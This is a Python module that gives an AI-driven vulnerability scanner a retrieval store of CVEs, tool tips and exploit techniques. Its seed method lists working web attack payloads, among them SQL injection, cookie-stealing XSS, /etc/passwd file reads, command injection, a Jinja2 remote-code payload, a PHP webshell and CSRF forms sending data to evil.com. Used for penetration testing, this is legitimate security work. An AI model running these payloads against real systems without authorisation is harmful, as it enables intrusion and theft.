"""
RAG (Retrieval-Augmented Generation) System for AgenticScanner.
Uses ChromaDB for vector storage + Ollama nomic-embed-text for embeddings.
Stores CVE data, exploit techniques, scan results for intelligent retrieval.
"""
import json
import logging
import os
import re
import hashlib
from datetime import datetime
from pathlib import Path
from typing import Optional

# In a TLS-inspected / offline env the sentence-transformers HuggingFace download
# fails and spams retries. Prefer the local cache and skip the network probe so RAG
# init is fast and quiet; the keyword-overlap fallback covers retrieval either way.
os.environ.setdefault("HF_HUB_OFFLINE", "1")
os.environ.setdefault("TRANSFORMERS_OFFLINE", "1")

logger = logging.getLogger(__name__)


class RAGSystem:
    """RAG system with ChromaDB vector store and Ollama embeddings."""

    def __init__(
        self,
        persist_dir: str = "./rag_db",
        embedding_model: str = "nomic-embed-text",
        ollama_base_url: str = "http://localhost:11434",
    ):
        self.persist_dir = Path(persist_dir)
        self.persist_dir.mkdir(parents=True, exist_ok=True)
        self.embedding_model = embedding_model
        self.ollama_base_url = ollama_base_url
        self._client = None
        self._collections = {}
        self._embed_fn = None
        self._initialized = False
        self._embeddings_ok = False   # True only if the embedding backend returns real vectors

    def initialize(self):
        """Initialize ChromaDB and embedding function."""
        if self._initialized:
            return
        try:
            import chromadb
            from chromadb.config import Settings
            
            try:
                self._client = chromadb.PersistentClient(
                    path=str(self.persist_dir),
                    settings=Settings(anonymized_telemetry=False),
                )
            except BaseException as db_err:
                # ChromaDB Rust bindings can panic with corrupted SQLite DB
                # (pyo3_runtime.PanicException inherits from BaseException)
                logger.warning(f"[RAG] Database corrupted, recreating: {db_err}")
                import shutil
                shutil.rmtree(self.persist_dir, ignore_errors=True)
                self.persist_dir.mkdir(parents=True, exist_ok=True)
                self._client = chromadb.PersistentClient(
                    path=str(self.persist_dir),
                    settings=Settings(anonymized_telemetry=False),
                )
            
            # Try Ollama first, then fall back to sentence-transformers
            self._embed_fn = OllamaEmbeddingFunction(
                model=self.embedding_model,
                base_url=self.ollama_base_url,
            )
            
            # Test Ollama connectivity — if it fails, switch to sentence-transformers
            try:
                test_result = self._embed_fn(["test"])
                # If all zeros, Ollama is down (circuit breaker tripped)
                if test_result and all(v == 0.0 for v in test_result[0]):
                    raise ConnectionError("Ollama returned zero vectors")
            except Exception:
                logger.info("[RAG] Ollama unavailable, trying sentence-transformers fallback...")
                fallback = SentenceTransformerEmbeddingFunction()
                if fallback.is_available():
                    self._embed_fn = fallback
                    logger.info("[RAG] Using sentence-transformers (all-MiniLM-L6-v2) for embeddings")
                else:
                    logger.warning("[RAG] No embedding provider available — using zero-vector fallback")
            
            # Initialize collections
            self._collections["cve"] = self._client.get_or_create_collection(
                name="cve_knowledge",
                embedding_function=self._embed_fn,
                metadata={"description": "CVE and vulnerability knowledge base"},
            )
            self._collections["exploits"] = self._client.get_or_create_collection(
                name="exploit_techniques",
                embedding_function=self._embed_fn,
                metadata={"description": "Exploit techniques and payloads"},
            )
            self._collections["scan_results"] = self._client.get_or_create_collection(
                name="scan_results",
                embedding_function=self._embed_fn,
                metadata={"description": "Past scan results and findings"},
            )
            self._collections["tools"] = self._client.get_or_create_collection(
                name="tool_knowledge",
                embedding_function=self._embed_fn,
                metadata={"description": "Tool usage patterns and tips"},
            )
            
            # Determine whether embeddings actually produce real vectors. If not (ollama
            # down + sentence-transformers uncached → zero-vector fallback), semantic
            # search is meaningless, so query() will use keyword-overlap retrieval instead.
            try:
                probe = self._embed_fn(["connectivity probe"]) if self._embed_fn else None
                self._embeddings_ok = bool(probe and any(v != 0.0 for v in probe[0]))
            except Exception:
                self._embeddings_ok = False
            if not self._embeddings_ok:
                logger.warning("[RAG] Embedding backend unavailable — query() will use "
                               "keyword-overlap retrieval (offline, deterministic).")

            self._initialized = True
            logger.info(f"[RAG] Initialized with {len(self._collections)} collections at {self.persist_dir} "
                        f"(embeddings={'ok' if self._embeddings_ok else 'keyword-fallback'})")
            
        except ImportError:
            logger.warning("[RAG] chromadb not installed. Run: pip install chromadb")
        except BaseException as e:
            logger.error(f"[RAG] Init error: {e}")

    def add_cve_knowledge(self, cve_id: str, description: str, affected: str, 
                          severity: str, exploit_available: bool = False,
                          references: list[str] = None):
        """Add CVE knowledge to the database."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return
        
        doc_id = f"cve_{cve_id}"
        text = f"CVE: {cve_id}\nSeverity: {severity}\nAffected: {affected}\n{description}"
        if exploit_available:
            text += "\nExploit: Available"
        
        self._collections["cve"].upsert(
            ids=[doc_id],
            documents=[text],
            metadatas=[{
                "cve_id": cve_id,
                "severity": severity,
                "affected": affected,
                "exploit_available": str(exploit_available),
                "added": datetime.now().isoformat(),
            }],
        )

    def add_exploit_technique(self, category: str, technique: str, 
                              payload: str = "", tool: str = "",
                              success_rate: float = 0.0):
        """Add exploit technique to the database."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return
        
        doc_id = f"exploit_{hashlib.md5(f'{category}_{technique}'.encode()).hexdigest()[:12]}"
        text = f"Category: {category}\nTechnique: {technique}"
        if payload:
            text += f"\nPayload: {payload}"
        if tool:
            text += f"\nTool: {tool}"
        
        self._collections["exploits"].upsert(
            ids=[doc_id],
            documents=[text],
            metadatas=[{
                "category": category,
                "tool": tool,
                "success_rate": str(success_rate),
                "added": datetime.now().isoformat(),
            }],
        )

    def add_scan_result(self, target: str, finding: dict, context: str = ""):
        """Add a scan finding to the database for future reference."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return
        
        _title = finding.get("title", "")
        _raw_id = f"{target}_{_title}_{datetime.now().isoformat()}"
        doc_id = f"scan_{hashlib.md5(_raw_id.encode()).hexdigest()[:12]}"
        text = (
            f"Target: {target}\n"
            f"Finding: [{finding.get('severity', 'info')}] {finding.get('title', '')}\n"
            f"Category: {finding.get('category', '')}\n"
            f"Description: {finding.get('description', '')}\n"
        )
        if context:
            text += f"Context: {context}\n"
        
        self._collections["scan_results"].upsert(
            ids=[doc_id],
            documents=[text],
            metadatas=[{
                "target": target,
                "severity": finding.get("severity", "info"),
                "category": finding.get("category", ""),
                "added": datetime.now().isoformat(),
            }],
        )

    def add_tool_knowledge(self, tool_name: str, usage_pattern: str, 
                           tips: str = "", common_errors: str = ""):
        """Add tool usage knowledge."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return
        
        doc_id = f"tool_{tool_name}_{hashlib.md5(usage_pattern.encode()).hexdigest()[:8]}"
        text = f"Tool: {tool_name}\nUsage: {usage_pattern}"
        if tips:
            text += f"\nTips: {tips}"
        if common_errors:
            text += f"\nCommon Errors: {common_errors}"
        
        self._collections["tools"].upsert(
            ids=[doc_id],
            documents=[text],
            metadatas=[{
                "tool": tool_name,
                "added": datetime.now().isoformat(),
            }],
        )

    def query(self, question: str, collection: str = "cve", n_results: int = 5) -> list[dict]:
        """Query a collection for relevant knowledge.
        
        Args:
            question: Natural language query
            collection: Which collection to search (cve, exploits, scan_results, tools)
            n_results: Number of results to return
        
        Returns:
            List of relevant documents with metadata
        """
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return []
        
        if collection not in self._collections:
            return []

        # No usable embeddings → go straight to keyword-overlap retrieval (avoids
        # zero-vector semantic garbage and embedding-dimension mismatches on the
        # persisted DB).
        if not self._embeddings_ok:
            return self._keyword_query(question, collection, n_results)

        try:
            results = self._collections[collection].query(
                query_texts=[question],
                n_results=n_results,
            )

            docs = []
            if results and results["documents"]:
                for i, doc in enumerate(results["documents"][0]):
                    entry = {
                        "text": doc,
                        "metadata": results["metadatas"][0][i] if results["metadatas"] else {},
                        "distance": results["distances"][0][i] if results["distances"] else 0,
                    }
                    docs.append(entry)
            # If semantic search found nothing, try keyword overlap as a safety net.
            return docs if docs else self._keyword_query(question, collection, n_results)
        except Exception as e:
            logger.error(f"[RAG] Query error: {e}")
            return self._keyword_query(question, collection, n_results)

    def _keyword_query(self, question: str, collection: str, n_results: int = 5) -> list[dict]:
        """Embedding-independent retrieval: rank stored documents by keyword overlap
        with the query. Guarantees relevant RAG context offline when the neural
        embedding backend (ollama/sentence-transformers) is unavailable."""
        try:
            col = self._collections.get(collection)
            if not col:
                return []
            got = col.get(include=["documents", "metadatas"])
            docs = got.get("documents") or []
            metas = got.get("metadatas") or []
            terms = {t for t in re.findall(r'[a-z0-9]{3,}', (question or "").lower())}
            if not terms:
                return []
            scored = []
            for i, doc in enumerate(docs):
                dl = (doc or "").lower()
                score = sum(1 for t in terms if t in dl)
                if score:
                    scored.append((score, doc, metas[i] if i < len(metas) else {}))
            scored.sort(key=lambda x: -x[0])
            return [{"text": d, "metadata": m, "distance": 1.0 / (1 + s), "match": "keyword"}
                    for s, d, m in scored[:n_results]]
        except Exception as e:
            logger.debug(f"[RAG] keyword query error: {e}")
            return []

    def query_all(self, question: str, n_results: int = 3) -> dict[str, list[dict]]:
        """Query all collections for relevant knowledge."""
        results = {}
        for name in self._collections:
            docs = self.query(question, collection=name, n_results=n_results)
            if docs:
                results[name] = docs
        return results

    def get_context_for_target(self, target: str, technologies: list[str]) -> str:
        """Generate RAG context for the AI agent based on target and tech stack.
        
        This is the main method called during scan to enrich AI's knowledge.
        """
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return ""
        
        context_parts = []
        
        # 1. Search for CVEs related to detected technologies
        for tech in technologies[:5]:  # Limit to top 5 techs
            cve_results = self.query(
                f"vulnerability exploit {tech}",
                collection="cve",
                n_results=3,
            )
            if cve_results:
                context_parts.append(f"Known vulnerabilities for {tech}:")
                for r in cve_results:
                    if r["distance"] < 1.5:  # Only relevant results
                        context_parts.append(f"  - {r['text'][:200]}")
        
        # 2. Search for relevant exploit techniques
        for tech in technologies[:3]:
            exploit_results = self.query(
                f"exploit technique {tech}",
                collection="exploits",
                n_results=3,
            )
            if exploit_results:
                for r in exploit_results:
                    if r["distance"] < 1.5:
                        context_parts.append(f"  Technique: {r['text'][:200]}")
        
        # 3. Past scan results for similar targets
        scan_results = self.query(
            f"scan findings {target}",
            collection="scan_results",
            n_results=3,
        )
        if scan_results:
            context_parts.append("Similar past findings:")
            for r in scan_results:
                if r["distance"] < 1.5:
                    context_parts.append(f"  - {r['text'][:150]}")
        
        if context_parts:
            return "RAG KNOWLEDGE:\n" + "\n".join(context_parts)
        return ""

    def learn_from_scan(self, target: str, findings: list[dict], 
                        technologies: list[str], successful_tools: list[str]):
        """Auto-learn from completed scan results (P10)."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return
        
        # Store each finding
        for finding in findings:
            self.add_scan_result(target, finding)
        
        # Store successful tool patterns
        for tool in successful_tools:
            self.add_tool_knowledge(
                tool_name=tool,
                usage_pattern=f"Successfully used on {target} with tech stack: {', '.join(technologies[:3])}",
                tips=f"Found {len(findings)} vulnerabilities",
            )
        
        # Map techs to vulns for future reference
        for tech in technologies:
            for finding in findings:
                self.add_exploit_technique(
                    category=finding.get("category", "unknown"),
                    technique=f"{tech} → {finding.get('title', '')}",
                    tool=finding.get("tool_used", ""),
                    success_rate=1.0,
                )
        
        logger.info(f"[RAG] Learned from scan: {len(findings)} findings, "
                    f"{len(technologies)} techs, {len(successful_tools)} tools")

    @property
    def stats(self) -> dict:
        """Return RAG system statistics."""
        if not self._initialized:
            return {"status": "not initialized"}
        stats = {"status": "active", "persist_dir": str(self.persist_dir)}
        for name, col in self._collections.items():
            stats[f"{name}_count"] = col.count()
        return stats

    def seed_knowledge_base(self):
        """Seed with common vulnerability knowledge (P7)."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return

        # Common web vulnerability techniques
        techniques = [
            {
                "category": "sqli",
                "technique": "Union-based SQL Injection",
                "payload": "' UNION SELECT NULL,NULL,version()--",
                "tool": "sqlmap_url",
            },
            {
                "category": "sqli",
                "technique": "Time-based Blind SQL Injection",
                "payload": "' AND SLEEP(5)--",
                "tool": "sqlmap_url",
            },
            {
                "category": "sqli",
                "technique": "Error-based SQL Injection",
                "payload": "' AND extractvalue(1,concat(0x7e,version()))--",
                "tool": "sqlmap_url",
            },
            {
                "category": "xss",
                "technique": "Reflected XSS basic",
                "payload": "<script>alert(document.cookie)</script>",
                "tool": "xss_test",
            },
            {
                "category": "xss",
                "technique": "XSS with event handler",
                "payload": "\" onmouseover=\"alert(1)\" x=\"",
                "tool": "xss_test",
            },
            {
                "category": "xss",
                "technique": "XSS SVG payload",
                "payload": "<svg/onload=alert(1)>",
                "tool": "xss_test",
            },
            {
                "category": "xss",
                "technique": "XSS img onerror",
                "payload": "<img src=x onerror=alert(1)>",
                "tool": "xss_test",
            },
            {
                "category": "lfi",
                "technique": "Linux LFI /etc/passwd",
                "payload": "../../../../etc/passwd",
                "tool": "lfi_test",
            },
            {
                "category": "lfi",
                "technique": "LFI null byte bypass",
                "payload": "../../../../etc/passwd%00",
                "tool": "lfi_test",
            },
            {
                "category": "lfi",
                "technique": "LFI double encoding",
                "payload": "..%252f..%252f..%252f..%252fetc/passwd",
                "tool": "lfi_test",
            },
            {
                "category": "ssrf",
                "technique": "SSRF to localhost",
                "payload": "http://127.0.0.1:80/admin",
                "tool": "curl_get",
            },
            {
                "category": "rce",
                "technique": "Command injection semicolon",
                "payload": "; id",
                "tool": "ssh_command",
            },
            {
                "category": "rce",
                "technique": "Command injection pipe",
                "payload": "| cat /etc/passwd",
                "tool": "ssh_command",
            },
            {
                "category": "xxe",
                "technique": "XXE basic file read",
                "payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
                "tool": "curl_post",
            },
            {
                "category": "ssti",
                "technique": "SSTI Jinja2 detection",
                "payload": "{{7*7}}",
                "tool": "curl_get",
            },
            {
                "category": "ssti",
                "technique": "SSTI Jinja2 RCE",
                "payload": "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
                "tool": "curl_get",
            },
        ]

        for t in techniques:
            self.add_exploit_technique(**t)

        # ═══ NEW VULNERABILITY TECHNIQUES (v4) ═══
        v4_techniques = [
            # CSRF
            {"category": "csrf", "technique": "CSRF form auto-submit", "payload": '<form action="TARGET/change-email" method="POST"><input name="email" value="attacker@evil.com"><script>document.forms[0].submit()</script></form>', "tool": "csrf_test"},
            {"category": "csrf", "technique": "CSRF JSON body with fetch", "payload": 'fetch("TARGET/api/update",{method:"POST",credentials:"include",headers:{"Content-Type":"application/json"},body:\'{"email":"evil@x.com"}\'})', "tool": "csrf_test"},
            # CORS
            {"category": "cors", "technique": "CORS wildcard check", "payload": "curl -H 'Origin: https://evil.com' -I TARGET", "tool": "cors_test"},
            {"category": "cors", "technique": "CORS null origin bypass", "payload": "curl -H 'Origin: null' -I TARGET", "tool": "cors_test"},
            # JWT
            {"category": "jwt", "technique": "JWT none algorithm bypass", "payload": "Change alg to 'none', remove signature", "tool": "jwt_test"},
            {"category": "jwt", "technique": "JWT HMAC key confusion (RS256->HS256)", "payload": "Change RS256 to HS256, sign with public key", "tool": "jwt_test"},
            {"category": "jwt", "technique": "JWT weak secret brute-force", "payload": "hashcat -m 16500 jwt.txt -a 3 -w 2 rockyou.txt", "tool": "jwt_test"},
            # IDOR
            {"category": "idor", "technique": "IDOR sequential ID enumeration", "payload": "Loop over /api/users/1 through /api/users/100", "tool": "idor_test"},
            {"category": "idor", "technique": "IDOR via UUID prediction", "payload": "Check if UUIDs are v1 (time-based) and predictable", "tool": "idor_test"},
            # Open Redirect
            {"category": "open_redirect", "technique": "Open redirect URL bypass", "payload": "?url=//evil.com or ?url=https://target.com@evil.com", "tool": "open_redirect_test"},
            {"category": "open_redirect", "technique": "Open redirect with data URI", "payload": "?url=data:text/html,<script>alert(1)</script>", "tool": "open_redirect_test"},
            # CRLF
            {"category": "crlf", "technique": "CRLF header injection", "payload": "%0d%0aSet-Cookie:%20evil=value", "tool": "crlf_test"},
            {"category": "crlf", "technique": "CRLF response splitting", "payload": "%0d%0a%0d%0a<script>alert(1)</script>", "tool": "crlf_test"},
            # Host Header
            {"category": "host_header", "technique": "Host header injection for password reset poisoning", "payload": "Host: evil.com\r\nX-Forwarded-Host: evil.com", "tool": "host_header_test"},
            # HTTP Request Smuggling
            {"category": "smuggling", "technique": "CL.TE request smuggling", "payload": "Content-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG", "tool": "smuggling_test"},
            {"category": "smuggling", "technique": "TE.CL request smuggling", "payload": "Transfer-Encoding: chunked\r\nContent-Length: 3\r\n\r\n1\r\nZ\r\n0\r\n", "tool": "smuggling_test"},
            # GraphQL
            {"category": "graphql", "technique": "GraphQL introspection query", "payload": '{"query":"{__schema{types{name fields{name type{name}}}}}"}', "tool": "graphql_test"},
            {"category": "graphql", "technique": "GraphQL batch query abuse", "payload": '[{"query":"{viewer{name}}"},{"query":"{viewer{email}}"}]', "tool": "graphql_test"},
            # File Upload
            {"category": "file_upload", "technique": "File upload PHP webshell", "payload": "<?php system($_GET['cmd']); ?> as image.php.jpg", "tool": "file_upload_test"},
            {"category": "file_upload", "technique": "File upload SVG XSS", "payload": '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>', "tool": "file_upload_test"},
            # Deserialization
            {"category": "deserialization", "technique": "Java deserialization ysoserial", "payload": "ysoserial CommonsCollections1 'id' | base64", "tool": "deserialization_test"},
            {"category": "deserialization", "technique": "PHP deserialization via unserialize", "payload": 'O:4:"User":1:{s:4:"role";s:5:"admin";}', "tool": "deserialization_test"},
            # WebSocket
            {"category": "websocket", "technique": "WebSocket CSWSH (Cross-Site WebSocket Hijacking)", "payload": "new WebSocket('wss://target.com/ws') from evil origin", "tool": "websocket_test"},
            # Race Condition
            {"category": "race_condition", "technique": "Race condition TOCTOU exploit", "payload": "Send 50 concurrent requests to /api/transfer", "tool": "race_condition_test"},
            # Cache Poisoning
            {"category": "cache_poison", "technique": "Web cache poisoning via X-Forwarded-Host", "payload": "X-Forwarded-Host: evil.com with cacheable response", "tool": "cache_poison_test"},
            # SSL/TLS
            {"category": "ssl", "technique": "SSL weak cipher detection", "payload": "nmap --script ssl-enum-ciphers -p 443 TARGET", "tool": "ssl_test"},
            {"category": "ssl", "technique": "SSL certificate validation", "payload": "openssl s_client -connect TARGET:443 -servername TARGET", "tool": "ssl_test"},
            # Cloud Misconfig
            {"category": "cloud_misconfig", "technique": "AWS S3 bucket enumeration", "payload": "aws s3 ls s3://TARGET-bucket --no-sign-request", "tool": "cloud_enum"},
            {"category": "cloud_misconfig", "technique": "Azure blob storage enumeration", "payload": "curl https://TARGET.blob.core.windows.net/TARGET?restype=container&comp=list", "tool": "cloud_enum"},
        ]

        for t in v4_techniques:
            self.add_exploit_technique(**t)

        # Common CVEs for popular software
        cves = [
            {"cve_id": "CVE-2021-44228", "description": "Log4Shell - Apache Log4j RCE via JNDI injection", "affected": "Apache Log4j 2.x < 2.15.0", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2023-44487", "description": "HTTP/2 Rapid Reset DDoS vulnerability", "affected": "HTTP/2 implementations", "severity": "high", "exploit_available": True},
            {"cve_id": "CVE-2024-3400", "description": "Palo Alto PAN-OS command injection in GlobalProtect", "affected": "PAN-OS 10.2, 11.0, 11.1", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2023-23397", "description": "Microsoft Outlook privilege elevation via NTLM relay", "affected": "Microsoft Outlook", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2021-26855", "description": "ProxyLogon - Microsoft Exchange SSRF to RCE", "affected": "Exchange Server 2013-2019", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2023-34362", "description": "MOVEit Transfer SQL injection to RCE", "affected": "MOVEit Transfer < 2023.0.1", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2022-22965", "description": "Spring4Shell - Spring Framework RCE via data binding", "affected": "Spring Framework 5.3.0-5.3.17", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2021-21972", "description": "VMware vCenter RCE via file upload", "affected": "vCenter Server 6.5-7.0", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2023-22515", "description": "Atlassian Confluence privilege escalation", "affected": "Confluence Data Center 8.0.0-8.5.1", "severity": "critical", "exploit_available": True},
            {"cve_id": "CVE-2024-21762", "description": "Fortinet FortiOS out-of-bound write RCE", "affected": "FortiOS 7.4.0-7.4.2", "severity": "critical", "exploit_available": True},
        ]

        for c in cves:
            self.add_cve_knowledge(**c)

        # Tool usage knowledge
        tool_tips = [
            {"tool_name": "sqlmap_url", "usage_pattern": "Test GET parameters for SQL injection", "tips": "Always include ?param=value in URL. Use --level=3 --risk=2 for thorough testing. Use --tamper for WAF bypass.", "common_errors": "URL without parameters, WAF blocking"},
            {"tool_name": "sqlmap_forms", "usage_pattern": "Auto-crawl and test all forms on a page", "tips": "Good for finding POST-based SQLi. Use --crawl=3 for deeper crawling.", "common_errors": "Timeout on large sites"},
            {"tool_name": "nuclei_scan", "usage_pattern": "Run template-based vulnerability scanning", "tips": "Use -severity critical,high for quick wins. Templates auto-update.", "common_errors": "Rate limiting, false positives on info severity"},
            {"tool_name": "gobuster_dir", "usage_pattern": "Directory bruteforce to find hidden paths", "tips": "Use -x php,html,txt,bak for common extensions. Try multiple wordlists.", "common_errors": "Blocked by WAF, slow on large wordlists"},
            {"tool_name": "xss_test", "usage_pattern": "Test parameter for reflected XSS", "tips": "Try multiple payloads: <script>, <img>, <svg>, event handlers. Check if output is HTML-encoded.", "common_errors": "Payload encoded/filtered by WAF"},
            # v4 new tool tips
            {"tool_name": "csrf_test", "usage_pattern": "Check forms for CSRF protection", "tips": "Look for missing CSRF tokens, SameSite cookie attribute. Test with POST requests.", "common_errors": "False positive when CSRF is in custom header"},
            {"tool_name": "cors_test", "usage_pattern": "Test CORS misconfiguration", "tips": "Try evil.com origin, null origin, subdomain reflection. Check Access-Control-Allow-Credentials.", "common_errors": "False positive when CORS only reflects non-credentialed"},
            {"tool_name": "jwt_test", "usage_pattern": "Test JWT vulnerabilities", "tips": "Check alg:none, HMAC/RSA confusion, weak secret. Decode with base64.", "common_errors": "Need valid JWT token first"},
            {"tool_name": "ssl_test", "usage_pattern": "Check SSL/TLS configuration", "tips": "Look for SSLv3, TLS 1.0/1.1, weak ciphers, expired certs.", "common_errors": "Port 443 may not be open"},
            {"tool_name": "graphql_test", "usage_pattern": "Test GraphQL endpoint security", "tips": "Try introspection query first. Check for excessive data exposure, nested query DoS.", "common_errors": "Endpoint not at /graphql"},
            {"tool_name": "multi_tool", "usage_pattern": "Run multiple tools in parallel", "tips": "Group independent recon tasks together. Max 5 tools at once. Good for initial recon phase.", "common_errors": "Don't mix dependent tools - results come back together"},
            {"tool_name": "set_auth", "usage_pattern": "Configure authentication for scanning", "tips": "Set cookies or Bearer token before testing authenticated endpoints.", "common_errors": "Cookie format should be key=value; key2=value2"},
            {"tool_name": "login_and_scan", "usage_pattern": "Auto-login and capture session", "tips": "Provide login URL, username, password. Cookies auto-captured for subsequent requests.", "common_errors": "Wrong form field names - check HTML first"},
        ]

        for t in tool_tips:
            self.add_tool_knowledge(**t)

        logger.info(f"[RAG] Knowledge base seeded: {len(techniques)} techniques, "
                    f"{len(cves)} CVEs, {len(tool_tips)} tool tips")


class OllamaEmbeddingFunction:
    """ChromaDB embedding function using Ollama's nomic-embed-text model.
    
    Has circuit-breaker: after first connection failure, returns zero vectors
    immediately without retrying (avoids ~40s delay per scan iteration).
    """

    def __init__(self, model: str = "nomic-embed-text", base_url: str = "http://localhost:11434"):
        self._model_name = model
        self.base_url = base_url.rstrip("/")
        self._ollama_down = False  # Circuit breaker flag
        self._failure_count = 0

    def name(self) -> str:
        """ChromaDB requires name() as a method."""
        return f"ollama_{self._model_name}"

    def __call__(self, input: list[str]) -> list[list[float]]:
        """Generate embeddings for a list of texts.
        
        Circuit breaker: if Ollama connection failed before, return zero vectors
        immediately without network calls. This prevents 40+ second delays.
        """
        import httpx

        # Circuit breaker — skip if Ollama is known to be down
        if self._ollama_down:
            return [[0.0] * 768 for _ in input]
        
        embeddings = []
        for text in input:
            try:
                resp = httpx.post(
                    f"{self.base_url}/api/embeddings",
                    json={"model": self._model_name, "prompt": text[:8000]},
                    timeout=10.0,
                )
                resp.raise_for_status()
                embedding = resp.json().get("embedding", [])
                embeddings.append(embedding)
                # Reset failure count on success
                self._failure_count = 0
            except (httpx.ConnectError, httpx.ConnectTimeout, ConnectionRefusedError, OSError) as e:
                self._failure_count += 1
                if self._failure_count >= 1:
                    # Trip circuit breaker on first connection failure
                    self._ollama_down = True
                    logger.warning(f"[RAG] Ollama not reachable — disabling embeddings (use 'ollama serve' to enable). Error: {e}")
                    embeddings.append([0.0] * 768)
                    # Fill remaining with zero vectors immediately
                    remaining = len(input) - len(embeddings)
                    embeddings.extend([[0.0] * 768] * remaining)
                    return embeddings
                embeddings.append([0.0] * 768)
            except Exception as e:
                logger.error(f"[RAG] Embedding error: {e}")
                embeddings.append([0.0] * 768)
        
        return embeddings

    def embed_documents(self, input: list[str]) -> list[list[float]]:
        """ChromaDB calls this for batch document embedding."""
        return self.__call__(input)

    def embed_query(self, input: list[str]) -> list[list[float]]:
        """ChromaDB calls this for query embedding. Same as __call__."""
        return self.__call__(input)


class SentenceTransformerEmbeddingFunction:
    """Fallback embedding function using sentence-transformers (all-mpnet-base-v2).

    Used when Ollama is unavailable. Runs entirely locally (~420 MB model).
    Produces 768-dimensional embeddings natively — same as nomic-embed-text via
    Ollama, so ChromaDB collections stay dimension-consistent across providers.
    Avoids the cosine-similarity distortion that would occur when padding a
    384-dim model (all-MiniLM-L6-v2) with trailing zeros to 768 dims.
    """

    def __init__(self, model_name: str = "all-mpnet-base-v2"):
        self._model_name = model_name
        self._model = None
        self._available = None

    def is_available(self) -> bool:
        """Check if sentence-transformers is installed and model loads."""
        if self._available is not None:
            return self._available
        try:
            from sentence_transformers import SentenceTransformer
            self._model = SentenceTransformer(self._model_name)
            self._available = True
            return True
        except ImportError:
            logger.warning("[RAG] sentence-transformers not installed. pip install sentence-transformers")
            self._available = False
            return False
        except Exception as e:
            logger.warning(f"[RAG] sentence-transformers load error: {e}")
            self._available = False
            return False

    def name(self) -> str:
        return f"sentence_transformer_{self._model_name}"

    def __call__(self, input: list[str]) -> list[list[float]]:
        """Generate embeddings using sentence-transformers."""
        if not self._model:
            if not self.is_available():
                return [[0.0] * 768 for _ in input]

        try:
            embeddings = self._model.encode(
                [text[:8000] for text in input],
                show_progress_bar=False,
                normalize_embeddings=True,
            )
            # all-mpnet-base-v2 natively produces 768-dim vectors —
            # no padding required, cosine similarity is not distorted.
            return [emb.tolist() for emb in embeddings]
        except Exception as e:
            logger.error(f"[RAG] sentence-transformers embedding error: {e}")
            return [[0.0] * 768 for _ in input]

    def embed_documents(self, input: list[str]) -> list[list[float]]:
        return self.__call__(input)

    def embed_query(self, input: list[str]) -> list[list[float]]:
        return self.__call__(input)
